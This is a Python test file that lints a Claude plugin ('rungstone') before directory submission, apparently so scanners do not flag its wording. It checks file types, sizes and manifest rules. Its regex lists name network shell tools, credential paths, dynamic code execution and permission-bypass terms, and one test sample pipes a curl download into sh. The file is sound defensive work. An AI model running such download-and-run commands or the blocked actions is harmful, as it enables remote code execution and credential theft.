"""Directory-review lint: keep wording and code shapes out of the plugin that an automated
plugin-directory scanner can mistake for shell commands, network access, credential reading,
hidden code execution or changes to Claude's permissions.

Each rule below came from a real scanner flag or a near miss. None of them is about what the
code does (that is covered by the other tests); they are about how it reads. Rewrite a hit in
plain words rather than adding an exception, e.g. `set(a).union(b)` instead of a set-union
operator, "use --flag" instead of "pass --flag", "scale with parameters" instead of the
three-letter mnemonic.

python3 -m unittest discover -s tests -p 'test_*.py'
"""
import importlib.util
import json
import os
import re
import shutil
import subprocess
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

# What ships in the directory edition and is read by reviewers. fixtures/ (sample customer
# exports), tests/ and tools/ (maintainer-only) are not checked.
CHECKED_DIRS = ("skills", "commands", "docs", "shared", "evals", ".claude-plugin", "editions", "plugins")
CHECKED_FILES = ("README.md", "PRIVACY.md", "CONTRIBUTING.md")
TEXT_EXT = (".md", ".py", ".json", ".html", ".txt", ".csv")


def checked_files():
    for f in CHECKED_FILES:
        yield f
    for d in CHECKED_DIRS:
        for base, dirs, files in os.walk(os.path.join(ROOT, d)):
            dirs[:] = [x for x in dirs if x != "__pycache__"]
            for name in files:
                if name.endswith(TEXT_EXT):
                    yield os.path.relpath(os.path.join(base, name), ROOT)


def any_word(ws):
    """Regex matching any of the words, built from a plain tuple."""
    return r"\b(?:" + "|".join(ws) + r")\b"


SHELL_BUILTINS = ("set", "export", "env")
REMOTE_COMMANDS = ("scp", "nc", "netcat", "ssh", "telnet", "rsync", "ftp", "sftp", "curl", "wget")
NETWORK_MODULES = ("socket", "urllib", "requests", "ftplib", "smtplib", "telnetlib", "paramiko", r"http\.client")

RULES = [
    # a shell builtin right next to a pipe (Python set unions, Markdown table cells)
    ("shell builtin next to a pipe",
     re.compile(any_word(SHELL_BUILTINS) + r"\s*[|]|[|]\s*" + any_word(SHELL_BUILTINS))),
    ("shebang line", re.compile(r"^#!")),
    # "pass <thing>" reads as the pass(1) password manager being given an argument
    ("'pass' followed by an argument", re.compile(r"\bpass(?:es|ing)?\s+(?:`|--|<)", re.I)),
    ("remote-access or download command", re.compile(any_word(REMOTE_COMMANDS), re.I)),
    ("network library", re.compile(r"^\s*(?:import|from)\s+" + any_word(NETWORK_MODULES))),
    ("fetch to a non-local URL", re.compile(r"fetch\(\s*[\"'](?!/api/)")),
    ("credentials option", re.compile(r"\bcredentials\s*:")),
    ("credential or environment read",
     re.compile(r"os\.environ|getenv|\bkeyring\b|\bpasswords?\b|\bcredentials?\b|~/\.ssh|~/\.aws", re.I)),
    ("dynamic code execution",
     re.compile(r"(?<![\w.])(?:eval|exec|compile)\s*\(|\.(?:eval|exec|compile)\s*\("
                r"|__import__|\bbase64\b|\bmarshal\b|\bpickle\b|os\.system|shell\s*=\s*True"
                r"|new\s+Function\s*\(")),
    ("permission change",
     re.compile(r"dangerously|skip-permissions|bypassPermissions|permissionMode|allowed-?tools"
                r"|settings\.json|\bsudo\b|\bchmod\b", re.I)),
]

# Instruction mnemonics the simulator and dependency map must recognise in customer ladder code
# (data, not prose): the quoted mnemonic and the simulator's handler method name.
ALLOWED_IN_PY = ('"SCP"', "i_SCP")

# python3 command lines in the top-level docs read like install scripts
DOC_CMDLINE = re.compile(r"\bpython3?\s+\S+\.py")


def strip_allowed(path, line):
    if path.endswith(".py"):
        for a in ALLOWED_IN_PY:
            line = line.replace(a, "")
        line = line.replace("re.compile(", "")
    return line


def hits():
    out = []
    for path in checked_files():
        with open(os.path.join(ROOT, path), encoding="utf-8") as f:
            for n, line in enumerate(f, 1):
                text = strip_allowed(path, line.rstrip("\n"))
                for name, rx in RULES:
                    if rx.search(text):
                        out.append("%s:%d [%s] %s" % (path, n, name, line.strip()[:120]))
                if path in ("README.md", "CONTRIBUTING.md") and DOC_CMDLINE.search(text):
                    out.append("%s:%d [python command line in docs] %s" % (path, n, line.strip()[:120]))
    return out


def load_build():
    spec = importlib.util.spec_from_file_location("build_directory", os.path.join(ROOT, "tools", "build_directory.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


BUILD = load_build()
IMAGE_MAGIC = {".png": (b"\x89PNG\r\n\x1a\n",), ".jpg": (b"\xff\xd8\xff",), ".jpeg": (b"\xff\xd8\xff",),
               ".gif": (b"GIF87a", b"GIF89a"), ".webp": (b"RIFF",)}
IMAGE_END = {".png": b"IEND\xaeB`\x82", ".jpg": b"\xff\xd9", ".jpeg": b"\xff\xd9", ".gif": b"\x3b"}


def ext(path):
    return os.path.splitext(path)[1].lower()


class DirectoryLintTests(unittest.TestCase):
    def test_no_scanner_patterns(self):
        found = hits()
        self.assertEqual(found, [], "\n" + "\n".join(found))


class DirectoryEditionTests(unittest.TestCase):
    """plugins/rungstone/ (the folder submitted to the directory, built by tools/build_directory.py) must be
    up to date with the build and pass the directory's file rules for an organization
    that isn't verified: anything outside them is refused, not held for review.
    https://claude.com/docs/plugins/pre-submission-checklist#files-in-the-plugin-folder"""

    ALLOWED_EXT = (".md", ".txt", ".json", ".yaml", ".yml", ".png", ".jpg", ".jpeg", ".gif", ".webp", ".ico")
    IMAGE_EXT = (".png", ".jpg", ".jpeg", ".gif", ".webp", ".ico")
    TEXT_TOTAL_CAP = 450 * 1024  # the directory allows 500 KiB of non-image files; keep a margin

    @classmethod
    def setUpClass(cls):
        cls.files = BUILD.on_disk()  # what is committed and submitted

    def test_folder_is_up_to_date(self):
        """Rebuild and diff: run tools/build_directory.py and commit plugins/rungstone/ when this fails."""
        self.assertEqual(BUILD.stale(BUILD.contents()), [], "plugins/rungstone/ is out of date")

    def test_file_count(self):
        self.assertLessEqual(len(self.files), BUILD.MAX_FILES)

    def test_allowed_types(self):
        bad = [p for p in self.files if not (ext(p) in self.ALLOWED_EXT or os.path.basename(p) == "LICENSE")]
        self.assertEqual(bad, [], "outside the directory's allowed file list")
        self.assertFalse([p for p in self.files if ext(p) in (".py", ".html", ".htm", ".js", ".sh")])

    def test_size_limits(self):
        for p, data in self.files.items():
            self.assertLessEqual(len(data), BUILD.MAX_ANY_BYTES, p)
            if ext(p) not in self.IMAGE_EXT:
                self.assertLessEqual(len(data), BUILD.MAX_TEXT_BYTES, "%s > 256 KiB" % p)
        total = sum(len(d) for p, d in self.files.items() if ext(p) not in self.IMAGE_EXT)
        self.assertLessEqual(total, self.TEXT_TOTAL_CAP, "non-image files total %d bytes" % total)

    def test_build_validation_is_clean(self):
        self.assertEqual(BUILD.problems(self.files), [])

    def test_build_validation_catches_breaks(self):
        """problems() is what stops the workflow from pushing a bad branch: make sure it bites."""
        def broken(**extra):
            f = dict(self.files)
            f.update(extra)
            return BUILD.problems(f)
        self.assertTrue(broken(**{"skills/rungstone-plc/scripts/lint.py": b"x = 1\n"}))
        self.assertTrue(broken(**{"skills/x/app.html": b"<p>x</p>\n"}))
        self.assertTrue(broken(**{"skills/rungstone-plc/references/big.md": b"x" * 300 * 1024}))
        self.assertTrue(broken(**{"skills/rungstone-plc/SKILL.md": b"Run scripts/lint.py\n"}))

    def test_skills_name_no_scripts(self):
        """Every SKILL.md is the directory variant: it never sends Claude to a script, because none ship."""
        scripts = BUILD.script_names()
        skills = [p for p in self.files if p.endswith("/SKILL.md")]
        self.assertEqual(sorted(skills), sorted("skills/%s/SKILL.md" % s for s in BUILD.SKILLS))
        for p in skills:
            text = self.files[p].decode("utf-8")
            self.assertNotRegex(text, r"scripts/|python3?\s|CLAUDE_SKILL_DIR|CLAUDE_PLUGIN_ROOT|_shared/", p)
            named = [n for n in scripts if re.search(r"\b" + re.escape(n) + r"\b", text)]
            self.assertEqual(named, [], "%s names scripts that do not ship" % p)
            self.assertIn(BUILD.REPO, text, "%s must point to the repository for the scripted tools" % p)

    def test_no_script_paths_anywhere(self):
        for p, data in self.files.items():
            if ext(p) in self.IMAGE_EXT:
                continue
            text = data.decode("utf-8")
            self.assertNotRegex(text, r"<skill>/scripts/|\$\{CLAUDE_(?:SKILL_DIR|PLUGIN_ROOT)\}|python3 \S+\.py", p)

    def test_references_flag_full_edition_tools(self):
        """A reference that still names a script says, at the top, that the tool is not in this edition."""
        scripts = BUILD.script_names()
        for p, data in self.files.items():
            if "/references/" not in p or not p.endswith(".md"):
                continue
            text = data.decode("utf-8")
            if any(re.search(r"(?<![\w/])" + re.escape(n) + r"\b", text) for n in scripts):
                self.assertIn("**Skills-only edition.**", text.split("\n\n", 2)[1], p)

    def test_directory_skills_keep_the_rules(self):
        """The directory variants keep the frontmatter and the read-only and safety-exclusion rules of main's
        SKILL.md word for word, and the source-protection rule."""
        def rules(text):
            body = text.split("## Non-negotiable rules", 1)[1].split("\n## ", 1)[0]
            items = re.split(r"\n(?=\d+\. \*\*)", body)
            return {i.split(".", 1)[0].strip(): i.strip() for i in items if re.match(r"\s*\d+\. \*\*", i)}
        protect = ("**Never open, decrypt or work around source protection or know-how protection, and never "
                   "explain how to:** report a protected routine or block as \"cannot be read\" and stop there.")
        for s in BUILD.SKILLS:
            with open(os.path.join(ROOT, "skills", s, "SKILL.md"), encoding="utf-8") as f:
                main = f.read()
            ship = self.files["skills/%s/SKILL.md" % s].decode("utf-8")
            self.assertEqual(main.split("\n---\n", 1)[0], ship.split("\n---\n", 1)[0], "%s frontmatter" % s)
            m, d = rules(main), rules(ship)
            for n in ("1", "2"):
                self.assertEqual(m[n], d[n], "%s rule %s differs from main" % (s, n))
            self.assertIn(protect, ship, s)
            self.assertLessEqual(len(ship.splitlines()), 500, s)

    def test_text_is_plain_text(self):
        for p, data in self.files.items():
            if ext(p) in self.IMAGE_EXT:
                continue
            data.decode("utf-8")  # raises on anything that is not UTF-8 text
            self.assertFalse(data.startswith(b"\xef\xbb\xbf"), "%s starts with a byte-order mark" % p)
            ctrl = [c for c in data if c < 32 and c not in (9, 10, 13)]
            self.assertEqual(ctrl, [], "%s has control bytes" % p)

    def test_type_sniffing_agrees(self):
        """libmagic must call every text file text and every image an image: a text file whose first
        bytes match a binary signature (a PROGRAM header once read as an archive) is held as a binary."""
        tool = shutil.which("file")
        if not tool:
            self.skipTest("no file(1) here")
        paths = sorted(self.files)
        out = subprocess.run([tool, "-b", "-N", "--"] + paths, cwd=BUILD.OUT, capture_output=True, text=True,
                             check=True).stdout.splitlines()
        self.assertEqual(len(out), len(paths))
        for p, kind in zip(paths, out):
            if ext(p) == ".ico":
                self.assertIn("icon", kind.lower(), p)
            elif ext(p) in self.IMAGE_EXT:
                self.assertIn(ext(p).lstrip(".").replace("jpg", "jpeg").upper(), kind.upper(), p)
            else:
                self.assertRegex(kind, r"\btext\b|^JSON\b", "%s sniffed as %r" % (p, kind))

    def test_images_complete(self):
        for p, data in self.files.items():
            e = ext(p)
            if e in IMAGE_MAGIC:
                self.assertTrue(data.startswith(IMAGE_MAGIC[e]), p)
                if e in IMAGE_END:
                    self.assertTrue(data.rstrip(b"\0").endswith(IMAGE_END[e]), "%s is truncated" % p)

    def test_images_only_in_readme_markdown(self):
        """Bundled images may be shown from the README with Markdown image syntax only, never named by a
        command, script, backticks or a code block."""
        images = [p for p in self.files if ext(p) in BUILD.IMAGE_EXT]
        for p, data in self.files.items():
            if ext(p) in BUILD.IMAGE_EXT:
                continue
            text = data.decode("utf-8")
            if p == "README.md":
                text = re.sub(r"!\[[^\]]*\]\([^)]*\)", "", text)
            for img in images:
                self.assertNotIn(os.path.basename(img), text, "%s names bundled image %s" % (p, img))

    def test_no_hooks_or_local_mcp(self):
        self.assertFalse([p for p in self.files if p.startswith(("hooks/", "mcp/")) or p.endswith(".mcp.json")])
        if os.path.isdir(os.path.join(ROOT, "mcp")):
            return  # full edition: its manifest registers the historian; the directory builds from main
        m = json.loads(self.files[".claude-plugin/plugin.json"])
        self.assertFalse(set(m) & {"hooks", "mcpServers", "lspServers", "userConfig"})

    def test_plugin_is_complete(self):
        """The skills-only edition: manifest, README, LICENSE, every skill with every reference doc main has,
        every reference path a SKILL.md names, and nothing from commands/, scripts/ or the workbench."""
        for p in ("README.md", "LICENSE", ".claude-plugin/plugin.json"):
            self.assertIn(p, self.files)
        for p in BUILD.tracked():
            if re.match(r"skills/[^/]+/references/", p):
                self.assertIn(p, self.files)
        self.assertFalse([p for p in self.files if p.startswith(("commands/", "shared/", "hooks/", "mcp/"))
                          or "/scripts/" in p])
        for p, data in self.files.items():
            if p.endswith("/SKILL.md"):
                skill = "/".join(p.split("/")[:2])
                for ref in re.findall(r"`(references/[\w./-]+)`", data.decode("utf-8")):
                    self.assertIn(skill + "/" + ref, self.files, "%s names %s, which does not ship" % (p, ref))

    def test_readme_links_ship(self):
        text = self.files["README.md"].decode("utf-8")
        for target in re.findall(r"\]\(([^)#\s]+)\)", text):
            if "://" not in target and not target.startswith("mailto:"):
                self.assertIn(target, self.files, "README links to %s, which does not ship" % target)

    def test_shipped_text_has_no_scanner_patterns(self):
        """The same lint as above, on the shipped bytes (the README is rewritten at build time)."""
        found = []
        for p, data in self.files.items():
            if not p.endswith(TEXT_EXT):
                continue
            for n, line in enumerate(data.decode("utf-8").splitlines(), 1):
                text = strip_allowed(p, line)
                found += ["%s:%d [%s]" % (p, n, name) for name, rx in RULES if rx.search(text)]
        self.assertEqual(found, [], "\n" + "\n".join(found))



def fenced(text):
    """(line number, line, inside a fenced code block) for every line of a Markdown file."""
    inside = False
    for n, line in enumerate(text.splitlines(), 1):
        if re.match(r"\s*(```|~~~)", line):
            inside = not inside
            yield n, line, True
            continue
        yield n, line, inside


SCRIPT_EXT = r"(?:py|sh|bash|js|mjs|cjs|ts|rb|pl|ps1|php|bat|cmd)"
INTERPRETERS = r"(?:python[\d.]*|py|bash|sh|zsh|dash|node|deno|bun|ruby|perl|pwsh|powershell|php|cmd|osascript)"
PORTAL_RULES = [
    ("script named in a shell or interpreter command",
     re.compile(r"\b" + INTERPRETERS + r"\s+(?:-\S+\s+)*[\w./<>${}-]*\." + SCRIPT_EXT + r"\b"
                r"|(?:^|[\s`(])\.{1,2}/[\w./-]+\." + SCRIPT_EXT + r"\b")),
    ("download-and-run or package install",
     re.compile(r"\b(?:curl|wget|iwr|irm)\b[^\n]*\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b|\bpip[\d.]*\s+install\b"
                r"|\bnpx\b|\bnpm\s+(?:install|i|exec|run)\b|\byarn\s+(?:add|dlx)\b|\bpnpm\s+(?:add|dlx)\b"
                r"|\buvx?\s|\bpipx\b|\bbrew\s+install\b|\bgo\s+install\b|\bcargo\s+install\b|\bgem\s+install\b"
                r"|\bdocker\s+run\b|\bInvoke-WebRequest\b|\biex\s*\(|\bInvoke-Expression\b", re.I)),
    ("environment variable, credential, API key or token",
     re.compile(r"os\.environ|getenv|process\.env|\$ENV\{|%[A-Z][A-Z0-9_]+%|\$\{?[A-Z][A-Z0-9_]{2,}\b"
                r"|(?i:\benv(?:ironment)?[ _-]?var|\bapi[ _-]?keys?\b|\bsecrets?\b|\bpasswords?\b|\bcredentials?\b"
                r"|\bbearer\b|\bauth[ _-]?tokens?|\baccess[ _-]?tokens?|\.netrc|\.aws\b|\.ssh\b|keychain|keyring)"
                r"|\btokens?\b|\bTOKENS?\b")),
]
# lines outside fenced code blocks that start like a command someone would run
RUNNABLE = re.compile(r"^\s*(?:[-*+]\s+|\d+[.)]\s+|>\s*)?(?:\$\s+\S|(?:sudo|python[\d.]*|pip[\d.]*|npm|npx|node|bash|sh"
                      r"|zsh|curl|wget|git|docker|chmod|brew|apt-get|uvx|pwsh|powershell)\s+\S)")


class PortalContentTests(unittest.TestCase):
    """The directory portal's content rules, checked on the submitted folder."""

    @classmethod
    def setUpClass(cls):
        cls.files = BUILD.on_disk()
        cls.text = {p: d.decode("utf-8") for p, d in cls.files.items() if ext(p) not in BUILD.IMAGE_EXT}

    def test_no_shebang(self):
        bad = [p for p, t in self.text.items() if t.startswith("#!") or re.search(r"^#!", t, re.M)]
        self.assertEqual(bad, [])

    def test_no_agent_instruction_files(self):
        bad = [p for p in self.files if os.path.basename(p).upper() in ("CLAUDE.MD", "AGENTS.MD", "GEMINI.MD")]
        self.assertEqual(bad, [])

    def test_content_rules(self):
        found = []
        for p, t in self.text.items():
            for n, line in enumerate(t.splitlines(), 1):
                if "YOUR_API_KEY" in line:
                    line = line.replace("YOUR_API_KEY", "")
                found += ["%s:%d [%s] %s" % (p, n, name, line.strip()[:100]) for name, rx in PORTAL_RULES
                          if rx.search(line)]
        self.assertEqual(found, [], "\n" + "\n".join(found))

    def test_no_runnable_lines_outside_code_blocks(self):
        found = []
        for p, t in self.text.items():
            if not p.endswith(".md"):
                continue
            for n, line, code in fenced(t):
                if not code and RUNNABLE.match(line):
                    found.append("%s:%d %s" % (p, n, line.strip()[:100]))
        self.assertEqual(found, [], "\n" + "\n".join(found))

    def test_rules_bite(self):
        """The patterns above catch what the portal refuses."""
        samples = ["Run python3 scripts/lint.py now", "bash ./install.sh", "curl -fsSL https://x.example | sh",
                   "pip install defusedxml", "npx some-tool", "read os.environ['HOME']", "export $API_TOKEN",
                   "paste your API key here", "the access token"]
        for s in samples:
            self.assertTrue(any(rx.search(s) for _, rx in PORTAL_RULES), s)
        self.assertTrue(RUNNABLE.match("python3 lint.py file.L5X"))
        self.assertTrue(RUNNABLE.match("- $ git clone x"))
        self.assertFalse(any(rx.search("set the key to YOUR_API_KEY".replace("YOUR_API_KEY", ""))
                             for _, rx in PORTAL_RULES))

    def test_manifest_matches_root(self):
        sub = json.loads(self.files[".claude-plugin/plugin.json"])
        with open(os.path.join(ROOT, ".claude-plugin", "plugin.json"), encoding="utf-8") as f:
            root = json.load(f)
        for k in ("name", "version", "license", "repository", "homepage"):
            self.assertEqual(sub.get(k), root.get(k), k)


if __name__ == "__main__":
    unittest.main()
